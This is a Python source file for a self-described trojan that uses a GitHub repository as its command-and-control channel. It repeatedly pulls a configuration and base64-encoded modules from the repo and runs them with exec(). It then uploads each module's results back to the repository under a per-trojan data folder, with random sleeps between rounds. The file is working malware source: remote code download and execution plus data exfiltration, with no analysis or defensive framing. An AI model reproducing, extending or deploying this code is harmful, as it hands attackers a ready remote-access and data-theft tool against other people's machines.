import json
import base64
import sys
import time
import random
import threading
import queue
import os

from github import Github
from github import Auth

# using an access token
GH_TOKEN = os.getenv('GH_TOKEN')
REPO_NAME = os.getenv('REPO_NAME')
trojan_id = os.getenv('TROJAN_ID')

trojan_config = "config/%s.json" % trojan_id
configured = False
task_queue = queue.Queue()

def connect_to_github():
    auth = Auth.Token(GH_TOKEN)
    g = Github(auth=auth)
    print("[*] Connecting to Github")
    repo = g.get_repo(REPO_NAME)
    branch = repo.get_branch("master")
    return g, repo, branch

def get_file_contents(filepath):
    g, repo, branch = connect_to_github()
    try:
        file_content = repo.get_contents(filepath)
        print("[*] Found file %s" % filepath)
        return file_content.content
    except Exception as e:
        print("[*] File not found: %s - %s" % (filepath, e))
        return None

def get_trojan_config():
    global configured
    config_json = get_file_contents(trojan_config)
    config = json.loads(base64.b64decode(config_json))
    configured = True
    return config

def load_and_run_module(module_name):
    """Carga y ejecuta un módulo desde GitHub"""
    try:
        print("[*] Loading module: %s" % module_name)
        
        module_code = get_file_contents("modules/%s.py" % module_name)
        if module_code is None:
            print("[!] Could not download module: %s" % module_name)
            return None
            
        decoded_code = base64.b64decode(module_code).decode('utf-8')
        print("[*] Downloaded module code: %s" % module_name)
        
        module_namespace = {}
        exec(decoded_code, module_namespace)
        
        if 'run' in module_namespace:
            result = module_namespace['run']()
            print("[*] Module %s executed successfully" % module_name)
            return result
        else:
            print("[!] Module %s has no run() function" % module_name)
            return None
            
    except Exception as e:
        print("[!] Error executing module %s: %s" % (module_name, e))
        return None

def store_module_result(data):
    try:
        g, repo, branch = connect_to_github()
        remote_path = "data/%s/%d.data" % (trojan_id, random.randint(1000, 100000))
        repo.create_file(remote_path, "Trojan data", base64.b64encode(data.encode('utf-8')))
        print("[*] Data uploaded to: %s" % remote_path)
    except Exception as e:
        print("[!] Error storing result: %s" % e)

def module_runner(module):
    task_queue.put(1)
    try:
        result = load_and_run_module(module)
        if result:
            store_module_result(result)
    except Exception as e:
        print("[!] Error in module runner for %s: %s" % (module, e))
    finally:
        task_queue.get()

print("[*] Starting trojan...")
while True:
    if task_queue.empty():
        try:
            config = get_trojan_config()
            for task in config:
                print("[*] Starting task: %s" % task['module'])
                t = threading.Thread(target=module_runner, args=(task['module'],))
                t.start()
                time.sleep(random.randint(1, 5))
        except Exception as e:
            print("[!] Error in main loop: %s" % e)
    
    print("[*] Waiting...")
    time.sleep(random.randint(10, 30))
